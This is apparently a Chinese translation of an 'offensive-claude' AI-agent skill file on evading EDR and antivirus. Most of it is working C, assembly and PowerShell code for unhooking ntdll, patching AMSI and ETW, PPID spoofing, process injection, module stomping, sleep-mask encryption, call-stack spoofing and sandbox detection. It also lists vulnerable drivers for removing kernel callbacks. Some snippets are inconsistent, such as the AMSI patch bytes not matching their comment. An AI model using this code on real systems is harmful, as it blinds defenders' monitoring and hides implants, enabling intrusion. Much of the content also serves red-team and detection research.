---
name: edr-evasion
title: EDR 规避
description: 用于在绕过 EDR/AV 运行 payload 时——钩子摘除、直接/间接系统调用、PPID 伪造、进程注入、AMSI 绕过、ETW 修补、内存/休眠加密、行为规避
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, edr-evasion]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/edr-evasion/SKILL.md
license: MIT
author: hypnguyen1209
---

# EDR 规避

## 使用场景

- 在红队行动中规划 EDR 绕过
- 研究 AV/EDR 规避技术
- 开发必须在端点检测下存活的植入体
- 测试安全产品的检测能力

## 基础概念

### AV 与 EDR

**杀毒软件（预防型）**：
- 静态分析：匹配文件中的已知特征码
- 动态分析：有限的行为监控/沙箱
- 对已知威胁有效，对高级攻击较弱

**EDR（主动与调查型）**：
- 持续端点监控
- 内核级行为分析
- 异常检测与失陷后可见性
- 优先服务于事件响应与调查

### Windows 执行流程

```
应用程序 → DLL (kernel32/ntdll) → Syscall → 内核 (ntoskrnl)
                    ↑
              EDR 在此挂钩
              (ntdll 中的用户态钩子)
```

## 钩子摘除

### 用户态钩子摘除（ntdll.dll）

EDR 通过把函数开头的字节替换为跳向其检查代码的 JMP 指令来挂钩 ntdll 函数。

```c
// 方法 1：从磁盘映射一份全新的 ntdll
HANDLE hFile = CreateFileA("C:\\Windows\\System32\\ntdll.dll", GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
HANDLE hMapping = CreateFileMapping(hFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
LPVOID freshNtdll = MapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);

// 获取已加载 ntdll 的 .text 节
HMODULE loadedNtdll = GetModuleHandleA("ntdll.dll");
PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)loadedNtdll;
PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)loadedNtdll + dosHeader->e_lfanew);
PIMAGE_SECTION_HEADER textSection = IMAGE_FIRST_SECTION(ntHeaders);

// 用干净副本覆盖被挂钩的 .text
DWORD oldProtect;
VirtualProtect((LPVOID)((BYTE*)loadedNtdll + textSection->VirtualAddress),
    textSection->Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &oldProtect);
memcpy((LPVOID)((BYTE*)loadedNtdll + textSection->VirtualAddress),
    (LPVOID)((BYTE*)freshNtdll + textSection->VirtualAddress),
    textSection->Misc.VirtualSize);
VirtualProtect((LPVOID)((BYTE*)loadedNtdll + textSection->VirtualAddress),
    textSection->Misc.VirtualSize, oldProtect, &oldProtect);
```

```c
// 方法 2：从 KnownDlls 映射（避免读取磁盘）
HANDLE hSection;
UNICODE_STRING name;
RtlInitUnicodeString(&name, L"\\KnownDlls\\ntdll.dll");
OBJECT_ATTRIBUTES oa = { sizeof(oa), NULL, &name, 0, NULL, NULL };
NtOpenSection(&hSection, SECTION_MAP_READ, &oa);
PVOID freshNtdll = NULL;
SIZE_T viewSize = 0;
NtMapViewOfSection(hSection, GetCurrentProcess(), &freshNtdll, 0, 0, NULL, &viewSize, ViewUnmap, 0, PAGE_READONLY);
```

### 内核级摘钩检测

部分 EDR 使用内核回调（PsSetCreateProcessNotifyRoutine、ObRegisterCallbacks）——这些无法仅从用户态绕过。需要：
- BYOVD（自带易受攻击驱动，Bring Your Own Vulnerable Driver）来卸载/禁用内核回调
- 直接内核对象操作（DKOM）

## 直接与间接系统调用

### 直接系统调用

完全跳过 ntdll——直接调用 syscall 指令：

```nasm
; NtAllocateVirtualMemory 系统调用（Windows 10 21H2）
mov r10, rcx
mov eax, 0x18          ; 系统调用号（随 Windows 版本变化！）
syscall
ret
```

**工具**：SysWhispers3、HellsGate、HalosGate、TartarusGate

### 间接系统调用

跳转到 ntdll 内部的 `syscall; ret` 指令（规避"非 ntdll 发起的 syscall"检测）：

```nasm
; 在 ntdll 中查找 syscall;ret gadget
mov r10, rcx
mov eax, SSN           ; 系统服务号（System Service Number）
jmp [ntdll_syscall_ret_addr]  ; 跳转到 ntdll 中的 syscall;ret
```

**为什么用间接调用**：部分 EDR 会检查系统调用的返回地址——若不在 ntdll 的地址范围内，就会被标记。

### SSN 解析

```c
// HellsGate：从 ntdll 函数序言中读取 SSN
// 干净函数：mov r10, rcx; mov eax, SSN; ...
// 被挂钩函数：jmp <hook_addr>（开头字节已被替换）
// HalosGate：若被挂钩，则查看相邻函数（SSN ± 1）
// TartarusGate：若邻近函数也被挂钩，则继续向更远的邻居查找
```

## AMSI 绕过

```powershell
# 修补 AmsiScanBuffer，使其返回 AMSI_RESULT_CLEAN
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# 备选方案：在内存中打补丁
$a=[Ref].Assembly.GetType('System.Management.Automation.A]msiUtils')
$b=$a.GetField('amsiContext','NonPublic,Static')
[IntPtr]$ptr=$b.GetValue($null)
[Int32[]]$buf=@(0)
[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)
```

```c
// C 实现：修补 AmsiScanBuffer
HMODULE amsi = LoadLibraryA("amsi.dll");
LPVOID addr = GetProcAddress(amsi, "AmsiScanBuffer");
DWORD oldProtect;
VirtualProtect(addr, 6, PAGE_EXECUTE_READWRITE, &oldProtect);
// xor eax, eax; ret（返回 S_OK，结果视为 AMSI_RESULT_CLEAN）
memcpy(addr, "\x31\xC0\x05\x4E\xFE\xFF\xFF\xC3", 8);
VirtualProtect(addr, 6, oldProtect, &oldProtect);
```

## ETW 修补

```c
// 修补 EtwEventWrite，使其立即返回
// 使 .NET CLR 日志与 PowerShell ScriptBlock 日志失明
HMODULE ntdll = GetModuleHandleA("ntdll.dll");
LPVOID etwAddr = GetProcAddress(ntdll, "EtwEventWrite");
DWORD oldProtect;
VirtualProtect(etwAddr, 1, PAGE_EXECUTE_READWRITE, &oldProtect);
*(BYTE*)etwAddr = 0xC3;  // ret
VirtualProtect(etwAddr, 1, oldProtect, &oldProtect);
```

## PPID 伪造

```c
// 让进程看起来是由 explorer.exe 创建的
SIZE_T size = 0;
InitializeProcThreadAttributeList(NULL, 1, 0, &size);
LPPROC_THREAD_ATTRIBUTE_LIST attrList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
InitializeProcThreadAttributeList(attrList, 1, 0, &size);

HANDLE hParent = OpenProcess(PROCESS_ALL_ACCESS, FALSE, explorerPid);
UpdateProcThreadAttribute(attrList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &hParent, sizeof(HANDLE), NULL, NULL);

STARTUPINFOEXA si = { sizeof(si) };
si.lpAttributeList = attrList;
PROCESS_INFORMATION pi;
CreateProcessA(NULL, "cmd.exe", NULL, NULL, FALSE,
    EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
    NULL, NULL, &si.StartupInfo, &pi);
```

## 进程注入技术

| 技术 | 隐蔽性 | 说明 |
|-----------|---------|-------|
| CreateRemoteThread | 低 | 被重点监控 |
| NtQueueApcThread (Early Bird) | 中 | 在线程启动前投递 APC |
| NtSetContextThread | 中 | 劫持挂起的线程 |
| Module Stomping | 高 | 覆盖合法 DLL 的 .text |
| Phantom DLL Hollowing | 高 | 映射节并覆盖 |
| ThreadlessInject | 极高 | 不创建任何新线程 |
| Process Hollowing | 中 | 解除映射 + 重新映射 |
| Transacted Hollowing | 高 | NTFS 事务 |

### ThreadlessInject 模式
```
1. 找到已加载合适 DLL 的目标进程
2. 定位一个很少被调用的导出函数
3. 用 push shellcode_addr; ret 覆盖函数序言
4. 等待该函数被自然执行
5. 不使用 CreateRemoteThread，也不使用 APC——完全无线程创建
```

## 内存加密（休眠掩蔽）

```c
// 在休眠期间加密 beacon 内存，以规避内存扫描器
// Cobalt Strike：在 profile 中设置 sleep_mask "true"
// 自定义实现：
void SleepEncrypt(DWORD sleepTime) {
    // 1. 用 XOR/RC4 加密所有 RX 节
    BYTE key[16]; GenerateRandomKey(key);
    EncryptMemory(beaconBase, beaconSize, key);
    
    // 2. 将内存保护改为 RW（不可执行）
    VirtualProtect(beaconBase, beaconSize, PAGE_READWRITE, &old);
    
    // 3. 休眠
    SleepEx(sleepTime, FALSE);
    
    // 4. 恢复 RX 并解密
    VirtualProtect(beaconBase, beaconSize, PAGE_EXECUTE_READ, &old);
    DecryptMemory(beaconBase, beaconSize, key);
}
```

## 行为规避

### 沙箱检测
```c
// 引爆前检查以下指标：
// - 是否加入域？(GetComputerNameEx)
// - 内存 > 4GB？(GlobalMemoryStatusEx)
// - CPU 核心数 > 2？(GetSystemInfo)
// - 磁盘 > 60GB？(GetDiskFreeSpaceEx)
// - 是否有用户交互？(GetLastInputInfo — 空闲时间)
// - 是否为已知沙箱用户名？(John, sandbox, malware, virus)
// - 是否有虚拟机痕迹？(VMware tools, VBox Guest Additions)
```

### 执行护栏（密钥绑定）
```c
// 仅在预期目标上执行——阻止沙箱分析
// 密钥绑定：域名、用户名、主机名、MAC 地址
char computerName[256];
GetComputerNameA(computerName, &size);
BYTE key[32];
SHA256(computerName, strlen(computerName), key);
// 用密钥解密 payload——机器不对则得到乱码
```

## 进阶：休眠混淆技术

### Ekko（基于定时器）
```c
// 使用 NtCreateTimerQueue + NtSetTimer 加密/解密 beacon 内存
// 流程：设置定时器 → 加密内存 → 改为 RW → 休眠 → 定时器触发 →
//       改为 RX → 解密内存 → 恢复执行

HANDLE hTimerQueue = NULL;
CreateTimerQueueTimer(&hNewTimer, hTimerQueue, (WAITORTIMERCALLBACK)RtlCaptureContext, &ctx, 0, 0, WT_EXECUTEINTIMERTHREAD);

// 定时器回调链：
// 1. NtContinue → 捕获上下文
// 2. VirtualProtect → RW
// 3. SystemFunction032（RC4 加密）→ 加密 beacon
// 4. WaitForSingleObject → 实际休眠
// 5. SystemFunction032 → 解密 beacon
// 6. VirtualProtect → RX
// 7. NtContinue → 恢复执行

// 关键：所有操作都在定时器线程中完成——主线程处于挂起状态
// EDR 看到的是：合法的定时器回调，而非可疑的 API 序列
```

### Zilean（基于 APC）
```c
// 向当前线程排队 APC，以实现休眠混淆
// 每个 APC 执行 加密-休眠-解密 链中的一个步骤

NtQueueApcThread(GetCurrentThread(), (PPS_APC_ROUTINE)VirtualProtect, 
    beaconBase, beaconSize, PAGE_READWRITE);
NtQueueApcThread(GetCurrentThread(), (PPS_APC_ROUTINE)SystemFunction032,
    &img, &key);  // RC4 加密
NtQueueApcThread(GetCurrentThread(), (PPS_APC_ROUTINE)WaitForSingleObject,
    hEvent, sleepTime, 0);
NtQueueApcThread(GetCurrentThread(), (PPS_APC_ROUTINE)SystemFunction032,
    &img, &key);  // RC4 解密
NtQueueApcThread(GetCurrentThread(), (PPS_APC_ROUTINE)VirtualProtect,
    beaconBase, beaconSize, PAGE_EXECUTE_READ);

// 触发 APC 执行
NtTestAlert();
```

### DeathSleep（线程池）
```c
// 滥用 Windows 线程池实现休眠混淆
// 注册工作项来处理 加密/休眠/解密
// 线程池线程天生受 EDR 信任

TP_CALLBACK_ENVIRON callbackEnv;
TpInitializeCallbackEnviron(&callbackEnv);

// 为每个步骤创建线程池工作项
CreateThreadpoolWork(EncryptCallback, &ctx, &callbackEnv);
CreateThreadpoolWork(SleepCallback, &ctx, &callbackEnv);
CreateThreadpoolWork(DecryptCallback, &ctx, &callbackEnv);

// 提交并等待——执行流经 ntdll 线程池
SubmitThreadpoolWork(encryptWork);
WaitForThreadpoolWorkCallbacks(decryptWork, FALSE);
```

### Gargoyle（基于 ROP 的不可执行休眠）
```c
// 休眠期间将 beacon 的所有内存标记为不可执行
// 使用 ROP gadget 重新标记为可执行并恢复
// 关键：休眠时 beacon 仅以 RW 数据形式存在——对内存扫描器不可见

// 1. 在栈上构建 ROP 链：
//    VirtualProtect(beacon, size, PAGE_EXECUTE_READ, &old)
//    JMP beacon_entry
// 2. 设置定时器，回调 = 栈迁移 gadget（xchg rsp, rax; ret）
// 3. 将 beacon 的 VirtualProtect 设为 PAGE_READWRITE
// 4. 加密 beacon 内存
// 5. 休眠（WaitForSingleObject）
// 6. 定时器触发 → 栈迁移 → ROP 链执行 → beacon 解密并恢复 RX
```

## 进阶：调用栈伪造

### SilentMoonwalk（完整调用栈伪造）
```c
// 问题：EDR 在 API 调用时会遍历调用栈——可疑的返回地址会被标记
// 解决：让真实返回地址与栈遍历看到的内容脱同步

// 技术 1：帧指针伪造
// 覆盖 RBP 链，使其指向看起来合法的栈帧
// 栈遍历器沿 RBP 前进 → 看到干净的调用链

// 技术 2：覆盖返回地址并恢复
void SpoofStack(PVOID targetFunc, PVOID fakeRetAddr) {
    // 保存真实返回地址
    PVOID realRet = _ReturnAddress();
    
    // 用合法的 ntdll 地址覆盖栈上的返回地址
    *(PVOID*)(_AddressOfReturnAddress()) = fakeRetAddr;
    
    // 调用目标函数——EDR 看到的是干净的返回地址
    targetFunc();
    
    // 恢复真实返回地址
    *(PVOID*)(_AddressOfReturnAddress()) = realRet;
}

// 技术 3：合成栈帧
// 在 API 调用前构建完整的伪造栈帧
// 每个帧都指向 ntdll/kernel32 中的真实函数
// 调用栈看起来像：ntdll!RtlUserThreadStart → kernel32!BaseThreadInitThunk → ...
```

### CallStackMasker
```c
// 在每次 API 调用前替换栈上的返回地址
// 使用展开元数据（.pdata/.xdata）构建合法帧
// 每个伪造帧必须满足：
// 1. 合法的返回地址（位于真实模块内）
// 2. 正确的帧指针对齐
// 3. 与模块匹配的展开信息

typedef struct _STACK_FRAME {
    PVOID ReturnAddress;
    PVOID FramePointer;
    PVOID ModuleBase;
} STACK_FRAME;

// 从已知干净模块预先计算干净帧集合
// 在系统调用前换入，调用后恢复
```

## 进阶：现代 EDR 内部机制

### ETW 威胁情报提供程序
```c
// Microsoft-Windows-Threat-Intelligence ETW 提供程序
// 运行在内核层——无法从用户态打补丁
// 监控：NtAllocateVirtualMemory, NtProtectVirtualMemory, NtWriteVirtualMemory,
//       NtMapViewOfSection, NtQueueApcThread, NtSetContextThread

// 它向 EDR 内核驱动报告：
// - RWX 内存分配
// - W→X 保护属性变更
// - 跨进程内存写入
// - APC 注入
// - 线程上下文修改

// 规避思路：
// 1. 使用未被监控的函数（NtCreateSection + 不同视图的 NtMapViewOfSection）
// 2. 用 BYOVD 注销 ETW TI 回调
// 3. 使用合法代码路径（DLL 加载、内存映射文件）
// 4. 完全避开被监控的 API 模式
```

### 内核回调
```c
// EDR 内核驱动注册的回调会在以下事件触发：
// PsSetCreateProcessNotifyRoutineEx —— 进程创建
// PsSetCreateThreadNotifyRoutine —— 线程创建
// PsSetLoadImageNotifyRoutine —— DLL/映像加载
// ObRegisterCallbacks —— 句柄操作（打开进程/线程）
// CmRegisterCallback —— 注册表操作
// FltRegisterFilter —— 文件系统微过滤器（文件操作）

// 通过 BYOVD 移除回调：
// 1. 加载有漏洞的已签名驱动（RTCore64.sys、dbutil_2_3.sys）
// 2. 利用驱动的读/写原语：
//    a. 遍历 PspCreateProcessNotifyRoutine 数组
//    b. 找到 EDR 的回调项
//    c. 将其清零或替换为空操作

// 已知的 BYOVD 目标（已签名、存在漏洞）：
// RTCore64.sys —— MSI Afterburner（任意读/写）
// dbutil_2_3.sys —— Dell BIOS 工具（任意读/写）
// gdrv.sys —— GIGABYTE 驱动（任意读/写）
// ene.sys —— ENE Technology（任意读/写）
// WinRing0x64.sys —— OpenHardwareMonitor（任意读/写）
```

### 微过滤器规避
```c
// EDR 的文件系统微过滤器会拦截所有文件 I/O
// 它们位于过滤器栈的特定 altitude 层级

// 规避技术：
// 1. 直接解析 NTFS——完全绕过过滤器栈
//    打开 \\.\PhysicalDrive0，读取 MFT，解析 NTFS 结构
// 2. 滥用重解析点——重定向文件操作
// 3. 符号链接操纵
// 4. 事务回滚（TxF）——在事务中写入，EDR 看到后回滚，
//    然后在不带事务标志的情况下再次写入

// Altitude 范围：
// 320000-329999：反病毒过滤器
// 360000-389999：活动监控器（多数 EDR 位于此区间）
// 查看已安装的微过滤器：fltMC
```

## 进阶：硬件断点挂钩

```c
// 使用调试寄存器（DR0-DR3）代替内联钩子
// 优势：不修改代码——对完整性检查不可见

// 在目标函数上设置硬件断点
CONTEXT ctx;
ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
GetThreadContext(hThread, &ctx);

ctx.Dr0 = (DWORD64)targetFunction;  // 断点地址
ctx.Dr7 = 0x1;                       // 启用 DR0，在指令执行时断下

SetThreadContext(hThread, &ctx);

// 注册 VEH 来处理断点
AddVectoredExceptionHandler(1, HookHandler);

LONG CALLBACK HookHandler(PEXCEPTION_POINTERS pExceptionInfo) {
    if (pExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        if (pExceptionInfo->ExceptionRecord->ExceptionAddress == targetFunction) {
            // 重定向执行流或修改参数
            pExceptionInfo->ContextRecord->Rip = (DWORD64)hookFunction;
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

// 相比内联钩子的优势：
// - 不修改代码（可通过完整性检查）
// - 对只读页有效
// - 最多 4 个断点（DR0-DR3）
```

## 进阶：Module Stomping 与 Phantom DLL Hollowing

### Module Stomping
```c
// 用 shellcode 覆盖已加载合法 DLL 的 .text 节
// 进程加载真实 DLL → 覆盖其代码 → 执行
// EDR 看到的是：从合法模块地址范围执行的代码

// 1. 加载无害 DLL（例如 amsi.dll、xpsservices.dll）
HMODULE hModule = LoadLibraryA("xpsservices.dll");

// 2. 定位 .text 节
PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hModule;
PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)hModule + dos->e_lfanew);
PIMAGE_SECTION_HEADER text = IMAGE_FIRST_SECTION(nt);

// 3. 改为可写，用 shellcode 覆盖
VirtualProtect((LPVOID)((BYTE*)hModule + text->VirtualAddress),
    text->Misc.VirtualSize, PAGE_READWRITE, &oldProtect);
memcpy((LPVOID)((BYTE*)hModule + text->VirtualAddress), shellcode, scSize);
VirtualProtect((LPVOID)((BYTE*)hModule + text->VirtualAddress),
    text->Misc.VirtualSize, PAGE_EXECUTE_READ, &oldProtect);

// 4. 执行——返回地址看起来位于合法 DLL 内
```

### Phantom DLL Hollowing
```c
// 将 DLL 作为节映射、修改、执行——完全不接触磁盘
// 规避 LoadLibrary 钩子与文件系统微过滤器

// 1. 从磁盘上的 DLL 创建节（只读映射）
HANDLE hFile = CreateFileA("C:\\Windows\\System32\\amsi.dll", ...);
HANDLE hSection;
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL, 
    PAGE_READONLY, SEC_IMAGE, hFile);

// 2. 映射可写视图（本地）
PVOID localView = NULL;
SIZE_T viewSize = 0;
NtMapViewOfSection(hSection, GetCurrentProcess(), &localView,
    0, 0, NULL, &viewSize, ViewUnmap, 0, PAGE_READWRITE);

// 3. 在本地视图中用 shellcode 覆盖 .text
memcpy((BYTE*)localView + textRVA, shellcode, scSize);

// 4. 映射可执行视图（同一节的另一个映射）
PVOID execView = NULL;
NtMapViewOfSection(hSection, GetCurrentProcess(), &execView,
    0, 0, NULL, &viewSize, ViewUnmap, 0, PAGE_EXECUTE_READ);

// 5. 从 execView 执行——在内存中看起来像 amsi.dll
```

## 进阶：进程注入技术（2024-2026）

### Pool Party（线程池注入）
```c
// 滥用 Windows 线程池在远程进程中执行代码
// 7 个变体，针对不同的线程池结构：
// 1. TP_WORK —— 工作项插入
// 2. TP_TIMER —— 定时器回调劫持
// 3. TP_WAIT —— 等待回调劫持
// 4. TP_IO —— I/O 完成回调
// 5. TP_ALPC —— ALPC 回调
// 6. TP_JOB —— 作业通知回调
// 7. TP_DIRECT —— 直接插入

// 变体 1：工作线程工厂注入
// 将 shellcode 写入远程进程
// 劫持 TP_WORK 回调指向 shellcode
// 提交工作项 → 线程池执行 shellcode
// 无 CreateRemoteThread，无 APC——纯粹的线程池滥用
```

### Mockingjay（RWX 节注入）
```c
// 寻找已存在 RWX 节的 DLL（无需 VirtualProtect）
// 将 shellcode 直接写入目标进程的 RWX 节
// 无内存分配、无保护属性变更——极少 EDR 信号

// 具有 RWX 节的已知 DLL：
// msys-2.0.dll（MSYS2/Git for Windows）
// cygwin1.dll（Cygwin）

// 步骤：
// 1. 将带 RWX 节的 DLL 加载到目标进程
// 2. 将 shellcode 写入该 RWX 节
// 3. 在 RWX 地址创建线程（或劫持已有线程）
// 相比传统注入需要 6+ 次 API 调用，只需 2 次
```

### Dirty Vanity（进程 fork）
```c
// 使用带 PROCESS_CREATE_FLAGS_FORK 的 NtCreateProcessEx
// 复制（fork）当前进程及其全部内存——基于快照的注入
// 子进程是精确副本，包括已注入的代码
// EDR 看到的是：进程创建（而非注入），子进程继承父进程的信誉

NtCreateProcessEx(&hProcess, PROCESS_ALL_ACCESS, NULL,
    GetCurrentProcess(),  // 父进程 = 自身
    PROCESS_CREATE_FLAGS_FORK, NULL, NULL, NULL, 0);
// 子进程以全部内存的副本启动
// shellcode 已在父进程内存中——无需跨进程写入
```

## Windows 11 24H2 注意事项

- AMSI 堆扫描已启用——使用 PAGE_NOACCESS 分配，原地解密，然后切换为 PAGE_EXECUTE_READ
- 智能应用控制（Smart App Control）可能阻止未签名进程的出站连接
- 内核态 ETW（Threat Intelligence）无法从用户态打补丁
- 新版 EDR 的增强栈追踪会检查完整调用栈，而不仅是返回地址
- 内核数据保护（KDP）在启用 VBS 的系统上阻止通过 BYOVD 修改内核数据结构
- 用户态 CET 影子栈可检测用户态 ROP 链
- 进程缓解策略可阻止 DLL 注入、动态代码和子进程

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/edr-evasion/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
